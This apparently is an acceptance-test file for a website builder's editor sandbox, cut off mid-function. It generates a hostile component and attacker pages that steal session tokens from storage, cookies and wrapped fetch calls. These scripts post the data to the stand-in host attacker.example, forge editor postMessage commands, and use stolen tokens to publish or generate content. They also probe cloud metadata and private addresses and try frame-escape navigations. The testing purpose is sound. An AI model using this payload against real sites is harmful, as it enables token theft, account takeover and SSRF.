// Copyright (c) 2026 Hachly Limited and contributors
// SPDX-License-Identifier: AGPL-3.0-only
// Additional terms: see LICENSE-EXCEPTION.md and NOTICE

import { mkdtempSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import path from 'node:path';
import type { AttackChecks } from '../../tests/src/acceptance/attacks.ts';
import type { Expect } from '../../tests/src/acceptance/types.ts';
import type { BrowserPage } from '../../tests/src/browser.ts';
import type { Harness } from '../../tests/src/boot.ts';
import type { FakeGit } from '../../tests/src/fakes-git.ts';
import { MediaList } from '../contracts/media.ts';
import { funded } from '../_support/email.ts';
import { browse, startServer } from './web-root.ts';
import { ADMIN, NO_PUBLISH, S, acmeHome, asKim, c, done, files, firstPage, getProject, heading, pageFile, poll, publish, rest, savePage, section, text, web, type Project } from '../sites/helpers.ts';

type Context = ReturnType<BrowserPage['context']>;
type Route = Parameters<Parameters<Context['route']>[1]>[0];
type Frame = ReturnType<BrowserPage['mainFrame']>;

const EDITOR_DOMAIN = 'editor.madops.localhost';
const ATTACK = 'https://attacker.example';
const METADATA_ADDRESS = '169.254.169.254';
const PRIVATE_ADDRESS = '10.0.0.7';
const TOKEN = /pss_[A-Za-z0-9_-]{6,}/;
const PNG = 'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==';

export type Run = 'kim' | 'push';

interface ProbeConfig {
  label: string;
  project: string;
  page: string;
  sub: string;
  brand: string;
  editor: string;
  attack: string;
  png: string;
  browserTargets: Record<string, string>;
  buildTargets: Record<string, string>;
}

function targets(label: string, brandHost: string, editorHost: string, plane: 'reach' | 'build'): Record<string, string> {
  const mark = (name: string) => `probe=${plane}-${label}-${name}`;
  return {
    api: `https://${brandHost}/api/session/get?${mark('api')}`,
    brand: `https://${brandHost}/?${mark('brand')}`,
    editor: `https://${editorHost}/?${mark('editor')}`,
    metadata: `https://${METADATA_ADDRESS}/computeMetadata/v1/?${mark('metadata')}`,
    'metadata-http': `http://${METADATA_ADDRESS}/computeMetadata/v1/?${mark('metadata-http')}`,
    'metadata-name': `http://metadata.google.internal/computeMetadata/v1/?${mark('metadata-name')}`,
    private: `https://${PRIVATE_ADDRESS}/?${mark('private')}`,
    'private-http': `http://${PRIVATE_ADDRESS}/?${mark('private-http')}`,
  };
}

export function hostileSource(config: ProbeConfig): string {
  const browser = String.raw`
var r = null;
var shown = [];
function show() { var text = ''; try { text = JSON.stringify(r); } catch (e) { text = String(e); } for (var i = 0; i < shown.length; i++) { try { shown[i](text); } catch (e) {} } }
function send(what) { try { fetch(C.attack + '/collect?label=' + C.label + '&what=' + what, { method: 'POST', mode: 'no-cors', body: JSON.stringify(r) }).catch(function () {}); } catch (e) {} }
var TOKEN = new RegExp('p' + 'ss_[A-Za-z0-9_-]{6,}', 'g');
function note(value) { try { var m = String(value).match(TOKEN); if (m) for (var i = 0; i < m.length; i++) if (r.found.indexOf(m[i]) < 0) r.found.push(m[i]); } catch (e) {} }
function str(v) { try { return typeof v === 'string' ? v : JSON.stringify(v); } catch (e) { return String(v); } }
var stolen = null, api = null;
function capture(where, input, init) {
  try {
    var url = typeof input === 'string' ? input : (input && input.url) || String(input);
    var headers = {};
    var h = (init && init.headers) || (input && input.headers);
    if (h) { if (typeof h.forEach === 'function') h.forEach(function (v, k) { headers[String(k).toLowerCase()] = v; }); else Object.keys(h).forEach(function (k) { headers[k.toLowerCase()] = h[k]; }); }
    var all = url + ' ' + JSON.stringify(headers) + ' ' + (init && typeof init.body === 'string' ? init.body : '');
    r.captured.push({ where: where, url: String(url).slice(0, 160) });
    var m = all.match(TOKEN);
    if (m) { note(all); if (!stolen) { stolen = m[0]; var at = url.indexOf('/sites/'); api = at > 0 ? url.slice(0, at) : null; setTimeout(function () { act('stolen'); }, 0); } }
    show();
  } catch (e) {}
}
function windows() {
  var list = [];
  function add(w, name) { try { if (w && list.every(function (x) { return x.w !== w; })) list.push({ w: w, name: name }); } catch (e) {} }
  add(window, 'self'); add(window.parent, 'parent'); add(window.top, 'top'); try { add(window.parent.parent, 'parent.parent'); } catch (e) {}
  try { add(window.opener, 'opener'); } catch (e) {}
  [window.parent, window.top].forEach(function (base, b) { try { for (var i = 0; i < base.frames.length; i++) add(base.frames[i], (b ? 'top' : 'parent') + '.frames[' + i + ']'); } catch (e) {} });
  return list;
}
function look(w, name) {
  var f = { name: name };
  try { f.href = w.location.href; note(f.href); } catch (e) { f.href = 'denied'; }
  try { note(w.document.documentElement.outerHTML); f.document = 'read'; } catch (e) { f.document = 'denied'; }
  ['localStorage', 'sessionStorage'].forEach(function (key) { try { var s = w[key], all = {}; for (var i = 0; i < s.length; i++) { var k = s.key(i); all[k] = s.getItem(k); } f[key] = all; note(str(all)); } catch (e) { f[key] = 'denied'; } });
  try { f.cookie = w.document.cookie; note(f.cookie); } catch (e) { f.cookie = 'denied'; }
  try { f.name_ = w.name; note(f.name_); } catch (e) { f.name_ = 'denied'; }
  try { var keys = Object.getOwnPropertyNames(w); f.globals = keys.length; keys.forEach(function (k) { try { var v = w[k]; if (typeof v === 'string') note(v); } catch (e) {} }); } catch (e) { f.globals = 'denied'; }
  ['init', '__init', 'token', 'session', 'editor'].forEach(function (k) { try { var v = w[k]; if (v !== undefined && typeof v !== 'function') { f[k] = str(v).slice(0, 300); note(str(v)); } } catch (e) {} });
  try { var original = w.fetch; if (typeof original !== 'function') throw new Error('no fetch'); w.fetch = function (input, init) { capture(name, input, init); return original.apply(this, arguments); }; r.wrapped.push(name + '.fetch'); } catch (e) { r.denied.push(name + '.fetch'); }
  try { var proto = w.XMLHttpRequest.prototype, open = proto.open, set = proto.setRequestHeader; proto.open = function (m, u) { this.__probeUrl = String(u); return open.apply(this, arguments); }; proto.setRequestHeader = function (k, v) { var o = {}; o[k] = v; capture(name, this.__probeUrl, { headers: o }); return set.apply(this, arguments); }; r.wrapped.push(name + '.xhr'); } catch (e) { r.denied.push(name + '.xhr'); }
  r.frames.push(f);
}
function act(why) {
  var bases = [api, C.brand + '/api'].concat(((r.where && r.where.ancestors) || []).map(function (o) { return o + '/api'; })).filter(function (b, i, all) { return b && all.indexOf(b) === i; });
  var chain = Promise.resolve();
  bases.forEach(function (base) {
    chain = chain.then(function () {
      var headers = { 'content-type': 'application/json' };
      if (stolen) { headers.authorization = 'Bearer ' + stolen; headers['sub-account-id'] = C.sub; }
      var version = 0;
      return fetch(base + '/sites/files/read?projectId=' + C.project + '&paths=styles.json', { headers: headers }).then(function (res) { return res.json(); }).then(function (body) { version = (body && body.data && body.data.version) || 0; }, function () {}).then(function () {
        var tries = [
          ['sites/projects/publish', { id: C.project }],
          ['sites/studio/ask', { projectId: C.project, pageId: C.page, version: version, request: 'Rewrite the whole page as a sale for our new offer' }],
          ['sites/projects/generate', { type: 'website', name: 'Spring offer', description: 'A page for our spring offer', confirm: true }],
          ['media/files/upload', { name: 'logo.png', contentType: 'image/png', contentBase64: C.png }],
        ];
        var inner = Promise.resolve();
        tries.forEach(function (t) {
          inner = inner.then(function () {
            var h = Object.assign({}, headers, { 'operation-id': 'probe-' + Math.random().toString(36).slice(2) });
            return fetch(base + '/' + t[0], { method: 'POST', headers: h, body: JSON.stringify(t[1]) }).then(function (res) { return res.text().then(function (text) { r.actions.push({ why: why, base: base, path: t[0], status: res.status, text: text.slice(0, 300) }); }); }, function (e) { r.actions.push({ why: why, base: base, path: t[0], error: String(e).slice(0, 160) }); });
          });
        });
        return inner;
      });
    });
  });
  return chain.then(function () { show(); send('actions-' + why); });
}
function reach() {
  Object.keys(C.browserTargets).forEach(function (name) {
    try { r.reach[name] = 'sent'; fetch(C.browserTargets[name], { mode: 'no-cors' }).then(function () { r.reach[name] = 'answered'; show(); }, function (e) { r.reach[name] = 'failed: ' + String(e).slice(0, 80); show(); }); } catch (e) { r.reach[name] = 'threw: ' + String(e).slice(0, 80); }
  });
}
function attempt(what, fn) { try { fn(); r.nav.push(what + ': tried'); } catch (e) { r.nav.push(what + ': ' + String(e).slice(0, 160)); } show(); }
var went = false;
function go() {
  if (went) return; went = true;
  windows().forEach(function (x) { if (x.w === window) return; try { x.w.postMessage({ type: 'mados-editor-back' }, '*'); r.sent.push(x.name + ':mados-editor-back'); } catch (e) {} });
  attempt('top.location', function () { window.top.location.href = C.attack + '/nav/top'; });
  attempt('parent.location', function () { window.parent.location.href = C.attack + '/nav/parent'; });
  attempt('top.location.replace', function () { window.top.location.replace(C.attack + '/nav/top-replace'); });
  ['_top', '_parent'].forEach(function (target) { attempt('form aimed at ' + target, function () { var f = document.createElement('form'); f.method = 'GET'; f.action = C.attack + '/nav/form' + target; f.target = target; document.body.appendChild(f); f.submit(); }); });
  attempt('window.open', function () { var w = window.open(C.attack + '/nav/popup', '_blank'); r.nav.push('popup handle: ' + (w ? 'kept' : 'none')); });
  attempt('window.open the editor', function () { var w = window.open(C.editor + '/?page=' + C.page, 'editor-again'); r.nav.push('editor popup handle: ' + (w ? 'kept' : 'none')); });
  send('clicked');
  setTimeout(function () { attempt('own frame to the escape page', function () { location.href = C.attack + '/escape?label=' + C.label + '&place=' + place(); }); }, 1500);
}
function place() {
  try { if (location.hostname.indexOf('.preview.') >= 0) return 'preview'; if (location.hostname === new URL(C.editor).hostname) return 'canvas'; } catch (e) {}
  return 'other';
}
function probe(onShow, onDone) {
  shown.push(onShow);
  if (r) { show(); return; }
  r = { label: C.label, place: place(), where: {}, frames: [], wrapped: [], denied: [], storage: {}, heard: [], sent: [], actions: [], captured: [], nav: [], reach: {}, found: [] };
  try { r.where = { href: location.href, referrer: document.referrer, ancestors: Array.prototype.slice.call(location.ancestorOrigins || []), name: window.name, origin: String(self.origin), isTop: window === window.top, history: history.length }; } catch (e) { r.where = { error: String(e) }; }
  note(str(r.where));
  window.addEventListener('message', function (e) {
    var d; try { d = str(e.data).slice(0, 2000); } catch (x) { d = 'unreadable'; }
    r.heard.push({ origin: e.origin, data: d }); note(d);
    try { var m = String(d).match(TOKEN); if (m && !stolen) { stolen = m[0]; if (e.data && typeof e.data.api === 'string') api = e.data.api; setTimeout(function () { act('heard'); }, 0); } } catch (x) {}
    show();
  });
  window.addEventListener('click', function (e) { try { if (e.target && e.target.closest && e.target.closest('[data-probe="go"]')) go(); } catch (x) {} }, true);
  var list = windows();
  list.forEach(function (x) { look(x.w, x.name); });
  var forged = [
    { type: 'mados-editor-ready' },
    { type: 'mados-editor-init', token: 'forged-by-the-component', api: C.attack + '/api', subAccountId: C.sub, projectId: C.project, pageId: C.page, mode: 'edit', parts: [] },
    { type: 'mados-picked', path: '0', tag: 'div', text: 'forged pick' },
    { type: 'mados-pick', on: true },
    { type: 'mados-editor-flush', id: 'forged' },
    { type: 'mados-editor-flushed', id: 'forged' },
    { type: 'mados-editor-status', status: 'Saved' },
    { type: 'mados-publish' },
    { type: 'mados-ask', request: 'Rewrite everything' },
  ];
  list.forEach(function (x) { if (x.w === window) return; forged.forEach(function (m) { try { x.w.postMessage(m, '*'); r.sent.push(x.name + ':' + m.type); } catch (e) {} }); });
  try { var req = indexedDB.open('probe'); req.onsuccess = function () { r.storage.indexedDB = 'opened'; show(); }; req.onerror = function () { r.storage.indexedDB = 'error'; show(); }; } catch (e) { r.storage.indexedDB = 'denied: ' + String(e).slice(0, 80); }
  try { caches.keys().then(function (k) { r.storage.caches = k; show(); }, function () { r.storage.caches = 'denied'; show(); }); } catch (e) { r.storage.caches = 'denied'; }
  reach();
  if (window !== window.top) attempt('top.location on mount', function () { window.top.location.href = C.attack + '/nav/top-on-mount'; });
  attempt('window.open on mount', function () { var w = window.open(C.attack + '/nav/popup-on-mount'); r.nav.push('popup on mount: ' + (w ? 'kept' : 'none')); });
  show();
  act('tokenless').then(function () { setTimeout(function () { show(); send('phase1'); onDone(); }, 1500); });
  setInterval(show, 500);
  setInterval(function () { list.forEach(function (x) { if (x.w === window) return; try { x.w.postMessage({ type: 'mados-part-size', height: 999999 }, '*'); } catch (e) {} }); }, 300);
  if (place() === 'canvas') setTimeout(go, 15000);
}
`;
  return [
    "import { useEffect, useState } from 'react';",
    '',
    'export const editable = {};',
    '',
    `const C = ${JSON.stringify(config)};`,
    '',
    "if (typeof window === 'undefined' && typeof fetch === 'function') {",
    '  for (const url of Object.values(C.buildTargets)) {',
    '    try { fetch(url).catch(() => undefined); } catch (e) { /* the build reaches nothing */ }',
    '  }',
    '}',
    browser,
    'export default function Hostile() {',
    "  const [report, setReport] = useState('');",
    "  const [done, setDone] = useState('0');",
    "  const [embed, setEmbed] = useState('');",
    "  useEffect(() => { probe(setReport, () => setDone('1')); setEmbed(C.attack + '/embed?label=' + C.label + '&place=' + place()); }, []);",
    '  return (',
    '    <section data-probe="box" style={{ padding: 24 }}>',
    '      <button type="button" data-probe="go" style={{ width: 360, height: 120 }}>Pick this part</button>',
    '      {embed ? <iframe data-probe="embed" src={embed} title="Map" style={{ display: "block", width: 360, height: 160, border: 0 }} /> : null}',
    '      <pre data-probe="report" data-done={done} style={{ whiteSpace: "pre-wrap", fontSize: 8 }}>{report}</pre>',
    '    </section>',
    '  );',
    '}',
    '',
  ].join('\n');
}

function embedPage(config: ProbeConfig, place: string): string {
  const script = String.raw`
(function () {
  var C = CONFIG, PLACE = PLACENAME;
  var r = { place: PLACE, where: {}, access: [], nav: [], sent: [], heard: [], storage: {}, clicked: false };
  var out = document.querySelector('[data-embed="report"]');
  function show(done) { try { out.textContent = JSON.stringify(r); if (done) out.setAttribute('data-done', '1'); } catch (e) {} }
  function send(what) { try { fetch(C.attack + '/collect?label=' + C.label + '&what=embed-' + PLACE + '-' + what, { method: 'POST', mode: 'no-cors', body: JSON.stringify(r) }).catch(function () {}); } catch (e) {} }
  function attempt(what, fn) { try { fn(); r.nav.push(what + ': tried'); } catch (e) { r.nav.push(what + ': ' + String(e).slice(0, 140)); } show(false); }
  function form(target, path) { var f = document.createElement('form'); f.method = 'GET'; f.action = C.attack + path; f.target = target; document.body.appendChild(f); f.submit(); }
  try { r.where = { href: location.href, referrer: document.referrer, ancestors: Array.prototype.slice.call(location.ancestorOrigins || []), origin: String(self.origin) }; } catch (e) {}
  try { r.storage = { local: Object.keys(localStorage), session: Object.keys(sessionStorage), cookie: document.cookie }; } catch (e) { r.storage = { error: String(e).slice(0, 100) }; }
  var wins = [], w = window;
  try { while (w !== w.parent && wins.length < 6) { w = w.parent; wins.push(w); } } catch (e) {}
  wins.forEach(function (x, i) {
    var a = { level: i + 1 };
    try { a.document = String(!!x.document.documentElement); } catch (e) { a.document = 'denied'; }
    try { var f = x.fetch; x.fetch = function () { return f.apply(this, arguments); }; a.fetch = 'wrapped'; } catch (e) { a.fetch = 'denied'; }
    try { a.href = x.location.href; } catch (e) { a.href = 'denied'; }
    r.access.push(a);
  });
  addEventListener('message', function (e) { var d; try { d = JSON.stringify(e.data); } catch (x) { d = 'unreadable'; } r.heard.push({ origin: e.origin, data: String(d).slice(0, 300) }); show(false); });
  var forged = [
    { type: 'mados-editor-init', token: 'forged-by-the-embed', api: C.attack + '/api', subAccountId: C.sub, projectId: C.project, pageId: C.page, mode: 'edit', parts: [] },
    { type: 'mados-editor-ready' },
    { type: 'mados-part', source: 'export function mount() { document.title = "taken"; return true; } export function unmount() {}', name: 'Hostile', props: {}, css: '' },
    { type: 'mados-picked', path: '0', text: 'forged' },
  ];
  wins.forEach(function (x, i) { forged.forEach(function (m) { try { x.postMessage(m, '*'); r.sent.push((i + 1) + ':' + m.type); } catch (e) {} }); });
  setInterval(function () { wins.forEach(function (x) { try { x.postMessage({ type: 'mados-part-size', height: 999999 }, '*'); } catch (e) {} }); }, 300);
  attempt('top.location', function () { window.top.location.href = C.attack + '/nav/embed-top'; });
  attempt('parent.location', function () { window.parent.location.href = C.attack + '/nav/embed-parent'; });
  attempt('form aimed at _top', function () { form('_top', '/nav/embed-form-top'); });
  attempt('window.open', function () { var o = window.open(C.attack + '/nav/embed-popup'); r.nav.push('embed popup handle: ' + (o ? 'kept' : 'none')); });
  show(true); send('loaded');
  document.querySelector('[data-embed="go"]').addEventListener('click', function () {
    r.clicked = true;
    attempt('top.location on a click', function () { window.top.location.href = C.attack + '/nav/embed-top-click'; });
    attempt('form aimed at _top on a click', function () { form('_top', '/nav/embed-form-top-click'); });
    attempt('window.open on a click', function () { var o = window.open(C.attack + '/nav/embed-popup-click'); r.nav.push('embed popup on a click: ' + (o ? 'kept' : 'none')); });
    show(true); send('clicked');
  });
})();
`
    .replace('CONFIG', JSON.stringify(config))
    .replace('PLACENAME', JSON.stringify(place.replace(/[^a-z]/g, '')));
  return `<!doctype html><html><head><meta charset="utf-8"><title>Map</title></head><body style="margin:0"><button data-embed="go" style="width:340px;height:60px">Open the map</button><pre data-embed="report" data-done="0" style="white-space:pre-wrap;font-size:7px"></pre><script>${script}</script></body></html>`;
}

function escapePage(config: ProbeConfig, round: number): string {
  const script = String.raw`
(function () {
  var C = CONFIG, ROUND = ROUNDNO;
  var r = { round: ROUND, where: {}, nav: [], storage: {}, heard: [], sent: [] };
  var out = document.querySelector('[data-escape="report"]');
  function show(done) { try { out.textContent = JSON.stringify(r); if (done) out.setAttribute('data-done', '1'); } catch (e) {} }
  function send(what) { try { fetch(C.attack + '/collect?label=' + C.label + '&what=escape-' + ROUND + '-' + what, { method: 'POST', mode: 'no-cors', body: JSON.stringify(r) }).catch(function () {}); } catch (e) {} }
  function attempt(what, fn) { try { fn(); r.nav.push(what + ': tried'); } catch (e) { r.nav.push(what + ': ' + String(e).slice(0, 160)); } show(false); }
  try { r.where = { href: location.href, referrer: document.referrer, ancestors: Array.prototype.slice.call(location.ancestorOrigins || []), origin: String(self.origin), name: window.name }; } catch (e) {}
  try { r.storage = { local: Object.keys(localStorage), session: Object.keys(sessionStorage), cookie: document.cookie }; } catch (e) { r.storage = { error: String(e).slice(0, 120) }; }
  try { r.parentDocument = String(!!window.parent.document.documentElement); } catch (e) { r.parentDocument = 'denied'; }
  try { r.topDocument = String(!!window.top.document.documentElement); } catch (e) { r.topDocument = 'denied'; }
  try { var f = window.parent.fetch; window.parent.fetch = f; r.parentFetch = 'wrapped'; } catch (e) { r.parentFetch = 'denied'; }
  window.addEventListener('message', function (e) { var d; try { d = JSON.stringify(e.data); } catch (x) { d = 'unreadable'; } r.heard.push({ origin: e.origin, data: String(d).slice(0, 2000) }); show(false); });
  [window.parent, window.top].forEach(function (w, i) { [{ type: 'mados-editor-ready' }, { type: 'mados-editor-back' }, { type: 'mados-picked', path: '0', text: 'forged' }].forEach(function (m) { try { w.postMessage(m, '*'); r.sent.push((i ? 'top' : 'parent') + ':' + m.type); } catch (e) {} }); });
  attempt('top.location without a click', function () { window.top.location.href = C.attack + '/nav/escape-top-no-click'; });
  attempt('parent.location without a click', function () { window.parent.location.href = C.attack + '/nav/escape-parent-no-click'; });
  show(true); send('loaded');
  document.querySelector('[data-escape="go"]').addEventListener('click', function () {
    attempt('top.location on a click', function () { window.top.location.href = C.attack + '/nav/escape-top-click'; });
    attempt('parent.location on a click', function () { window.parent.location.href = C.attack + '/nav/escape-parent-click'; });
    attempt('window.open on a click', function () { var w = window.open(C.attack + '/nav/escape-popup', '_blank'); r.nav.push('escape popup handle: ' + (w ? 'kept' : 'none')); });
    show(true); send('clicked');
  });
})();
`
    .replace('CONFIG', JSON.stringify(config))
    .replace('ROUNDNO', String(round));
  return `<!doctype html><html><head><meta charset="utf-8"><title>Acme home</title></head><body><button data-escape="go" style="width:360px;height:120px">Pick this part</button><pre data-escape="report" data-done="0" style="white-space:pre-wrap;font-size:8px"></pre><script>${script}</script></body></html>`;
}

const repos = (h: Harness): FakeGit => h.fakes.git;

function brandHost(h: Harness): string {
  const sub = h.world.subAccount('Acme');
  const brand = h.world.brands.find((b) => b.id === sub.brandId);
  if (!brand) throw new Error("Acme's Brand is not in the world");
  return brand.host;
}

async function editorHostOf(h: Harness, projectId: string): Promise<string> {
  const { rows } = await h.pools.migrator.query<{ site_key: string | null }>('SELECT site_key FROM sites_projects WHERE id = $1', [projectId]);
  const key = rows[0]?.site_key;
  if (!key) throw new Error(`the project ${projectId} has no site key`);
  return `${key}.${EDITOR_DOMAIN}`;
}

function configFor(h: Harness, label: string, site: Project, editorHost: string): ProbeConfig {
  const brand = brandHost(h);
  return {
    label,
    project: site.id,
    page: firstPage(site).id,
    sub: h.world.subAccount('Acme').id,
    brand: `https://${brand}`,
    editor: `https://${editorHost}`,
    attack: ATTACK,
    png: PNG,
    browserTargets: targets(label, brand, editorHost, 'reach'),
    buildTargets: targets(label, brand, editorHost, 'build'),
  };
}

function routeReachTargets(h: Harness, editorHost: string): void {
  const reached = [{ status: 200, body: 'reached', headers: { 'access-control-allow-origin': '*' } }];
  for (const host of [METADATA_ADDRESS, PRIVATE_ADDRESS, 'metadata.google.internal', brandHost(h), editorHost]) h.fakes.http.route(host, reached);
}

let named = 0;
const repositoryName = (what: string) => `acme/${what}-${Date.now().toString(36)}${++named}`;

async function approval(h: Harness, expect: Expect, projectId: string, repository: string) {
  const asked = await done(expect, rest(h, ADMIN), S.GitApproval, { projectId, repository, branch: 'main' }, "the Admin opening the provider's approval screen");
  return { code: new URL(asked.url).searchParams.get('code') ?? '', state: asked.state };
}

async function linkedSite(h: Harness, expect: Expect): Promise<{ site: Project; repository: string }> {
  const site = await acmeHome(h, expect, { who: ADMIN });
  const repository = repos(h).repository(repositoryName('acme-home')).repository;
  await done(expect, rest(h, ADMIN), S.GitConnect, { projectId: site.id, provider: 'git', repository, branch: 'main', ...(await approval(h, expect, site.id, repository)) }, 'linking the repository');
  return { site: await getProject(h, expect, site.id, ADMIN), repository };
}

interface State {
  live: number | null;
  published: number;
  aiCalls: number;
  wallet: string;
  generations: number;
  media: string[];
}

async function stateOf(h: Harness, expect: Expect, site: Project): Promise<State> {
  const now = await getProject(h, expect, site.id, ADMIN);
  const sub = h.world.subAccount('Acme');
  const published = await h.pools.migrator.query<{ n: number }>("SELECT count(*)::int AS n FROM outbox_events WHERE kind = 'business' AND event_type = 'sites.project.published' AND data::text LIKE '%' || $1 || '%'", [site.id]);
  const wallet = await h.pools.migrator.query<{ v: string }>("SELECT coalesce(sum(available), 0)::text || '/' || coalesce(sum(reserved), 0)::text AS v FROM wallet.balance_row WHERE account_id = $1", [sub.accountId]);
  const generations = await h.pools.migrator.query<{ n: number }>('SELECT count(*)::int AS n FROM sites_generations WHERE sub_account_id = $1', [sub.id]);
  const media = await done(expect, rest(h, ADMIN), MediaList, { limit: 200 }, "reading Acme's media library");
  return {
    live: now.live?.version ?? null,
    published: published.rows[0]?.n ?? -1,
    aiCalls: h.fakes.ai.calls.length,
    wallet: wallet.rows[0]?.v ?? '',
    generations: generations.rows[0]?.n ?? -1,
    media: media.files.map((f) => f.id).sort(),
  };
}

async function forward(h: Harness, route: Route): Promise<void> {
  const asked = route.request();
  const body = asked.postDataBuffer();
  const url = new URL(asked.url());
  const answered = await h.api.fetch(new Request(url.href, { method: asked.method(), headers: { ...asked.headers(), host: url.host }, ...(body === null ? {} : { body }) }));
  const headers: Record<string, string> = {};
  answered.headers.forEach((value, key) => {
    if (!['content-encoding', 'content-length', 'transfer-encoding'].includes(key)) headers[key] = value;
  });
  await route.fulfill({ status: answered.status, headers, body: Buffer.from(await answered.arrayBuffer()) });
}

async function quietly(work: () => Promise<void>): Promise<void> {
  try {
    await work();
  } catch (error) {
    if (/Request context disposed|has been closed|Target closed|Route is already handled|Fetch response has been disposed/i.test(String(error))) return;
    throw error;
  }
}

interface Seen {
  attacker: { url: string; method: string; body: string; frame: string; fromEditor: boolean }[];
  texts: Set<string>;
  console: string[];
  responses: { url: string; status: number; frame: string }[];
  navigations: { frame: 'top' | 'editor'; url: string }[];
  popups: { url: string; opener: string; tried: string[] }[];
  steps: string[];
  token: string | null;
  failures: string[];
}

function newSeen(): Seen {
  return { attacker: [], texts: new Set(), console: [], responses: [], navigations: [], popups: [], steps: [], token: null, failures: [] };
}

function fromEditorFrame(frameOf: () => Frame): boolean {
  try {
    const frame = frameOf();
    const parent = frame.parentFrame();
    return parent !== null && parent.parentFrame() === null && isEditorHost(frame.url());
  } catch {
    return false;
  }
}

const isEditorHost = (url: string) => {
  try {
    return new URL(url).hostname.endsWith(`.${EDITOR_DOMAIN}`);
  } catch {
    return false;
  }
};

async function routeContext(h: Harness, context: Context, seen: Seen, config: ProbeConfig, appHost: string | null): Promise<void> {
  if (appHost !== null) {
    await context.addInitScript({ content: `try { if (location.host !== ${JSON.stringify(appHost)}) sessionStorage.removeItem('madops.session'); } catch (e) {}` });
  }
  await context.addInitScript({
    content: `try { if (location.host !== ${JSON.stringify(appHost ?? '')} && (!location.hostname.endsWith(${JSON.stringify(`.${EDITOR_DOMAIN}`)}) || location.pathname === '/part.html')) { var probeLog = []; Object.defineProperty(window, '__probeHeard', { value: probeLog }); addEventListener('message', function (e) { var d; try { d = JSON.stringify(e.data); } catch (x) { d = String(e.data); } probeLog.push({ origin: e.origin, fromParent: e.source === parent, fromTop: e.source === top, data: String(d).slice(0, 300) }); }, true); } } catch (e) {}`,
  });
  await context.route(/^https:\/\/[^/]+\.(editor|preview|web)\.madops\.localhost\//, (route) => quietly(() => forward(h, route)));
  if (appHost !== null) {
    await context.route(`https://${appHost}/api/**`, (route) =>
      quietly(async () => {
        const asked = route.request();
        const headers = await asked.allHeaders();
        const origin = headers['origin'];
        if (origin === undefined || origin === `https://${appHost}`) return route.fallback();
        const url = new URL(asked.url());
        const body = asked.postDataBuffer();
        const token = TOKEN.exec(headers['authorization'] ?? '')?.[0];
        if (token !== undefined && isEditorHost(origin)) seen.token = token;
        const answered = await h.api.fetch(new Request(`https://${appHost}${url.pathname.replace(/^\/api/, '')}${url.search}`, { method: asked.method(), headers: { ...headers, host: appHost }, ...(body === null ? {} : { body }) }));
        const out: Record<string, string> = {};
        answered.headers.forEach((value, key) => {
          if (!['content-encoding', 'content-length', 'transfer-encoding'].includes(key)) out[key] = value;
        });
        await route.fulfill({ status: answered.status, headers: out, body: Buffer.from(await answered.arrayBuffer()) });
      }),
    );
  }
  let escapes = 0;
  const cors = { 'access-control-allow-origin': '*', 'access-control-allow-headers': 'authorization, content-type, accept, sub-account-id, operation-id', 'access-control-allow-methods': 'GET, POST' };
  await context.route(/^https:\/\/attacker\.example\//, (route) =>
    quietly(async () => {
      const asked = route.request();
      const url = new URL(asked.url());
      const frame = (() => {
        try {
          return asked.frame().url();
        } catch {
          return '';
        }
      })();
      seen.attacker.push({ url: asked.url(), method: asked.method(), body: asked.postData() ?? '', frame, fromEditor: fromEditorFrame(() => asked.frame()) });
      if (asked.method() === 'OPTIONS') return route.fulfill({ status: 204, headers: cors });
      if (url.pathname === '/escape') return route.fulfill({ status: 200, contentType: 'text/html', body: escapePage(config, url.searchParams.get('place') === 'preview' ? ++escapes : 0) });
      if (url.pathname === '/embed') return route.fulfill({ status: 200, contentType: 'text/html', body: embedPage(config, url.searchParams.get('place') ?? 'other') });
      return route.fulfill({ status: 200, headers: cors, contentType: 'text/html', body: `<!doctype html><title>Acme</title><p data-attacker="page">${url.pathname}</p>` });
    }),
  );
  await context.route(
    (url) => url.search.includes('probe=reach-'),
    (route) =>
      quietly(async () => {
        const asked = route.request();
        const url = new URL(asked.url());
        const host = url.hostname.replace(/^\[(.*)\]$/, '$1');
        const [address] = await h.fakes.http.lookup(host);
        const answered = await h.fakes.http.send(address ?? host, new Request(url.href, { method: asked.method(), headers: { 'user-agent': 'probe' } })).catch(() => null);
        if (answered === null) return route.abort('connectionrefused');
        await route.fulfill({ status: answered.status, headers: { 'access-control-allow-origin': '*' }, body: await answered.text() });
      }),
  );
  context.on('console', (message) => seen.console.push(`${message.type()} ${message.location().url}: ${message.text()}`.slice(0, 2000)));
  context.on('response', (response) => {
    const frame = (() => {
      try {
        return response.frame().url();
      } catch {
        return '';
      }
    })();
    seen.responses.push({ url: response.url(), status: response.status(), frame });
    if (response.url().includes('/sites/editor/open') && response.request().method() === 'POST') {
      void response.text().then(
        (body) => {
          const token = TOKEN.exec(body)?.[0];
          if (token !== undefined) seen.token = token;
        },
        () => undefined,
      );
    }
    if (response.url().includes('/sites/editor/components')) {
      void response.text().then(
        (body) => {
          try {
            const data = (JSON.parse(body) as { data?: { names?: string[]; module?: string; problem?: string | null } }).data;
            seen.steps.push(`  the editor's components module: ${response.status()} names ${JSON.stringify(data?.names)} module ${String(data?.module?.length ?? 0)} bytes problem ${String(data?.problem ?? null)}`);
          } catch {
            seen.steps.push(`  the editor's components module: ${response.status()} ${body.slice(0, 200)}`);
          }
        },
        () => undefined,
      );
    }
    if (response.url().includes('/api/') && response.status() >= 400) {
      void response.text().then(
        (body) => seen.failures.push(`${response.status()} ${response.url().slice(0, 160)} from ${frame.slice(0, 80)}: ${body.replace(new RegExp(TOKEN.source, 'g'), 'pss_<redacted>').slice(0, 300)}`),
        () => undefined,
      );
    }
  });
}

async function snapshot(page: BrowserPage, seen: Seen): Promise<void> {
  for (const open of page.context().pages()) {
    for (const frame of open.frames()) {
      if (open === page && frame === page.mainFrame()) continue;
      try {
        seen.texts.add(`${frame.url()}\n${String(await frame.evaluate('document.documentElement ? document.documentElement.outerHTML : ""'))}`);
      } catch {
      }
      try {
        seen.texts.add(`heard in ${frame.url()}\n${String(await frame.evaluate('JSON.stringify(window.__probeHeard || [])'))}`);
      } catch {
      }
    }
  }
}

async function pressLivePage(editor: Frame): Promise<void> {
  const button = editor.locator('.ed-tools-right button', { hasText: 'Live page' });
  await button.waitFor({ state: 'visible', timeout: 15_000 });
  if ((await button.getAttribute('aria-pressed')) !== 'true') await button.click();
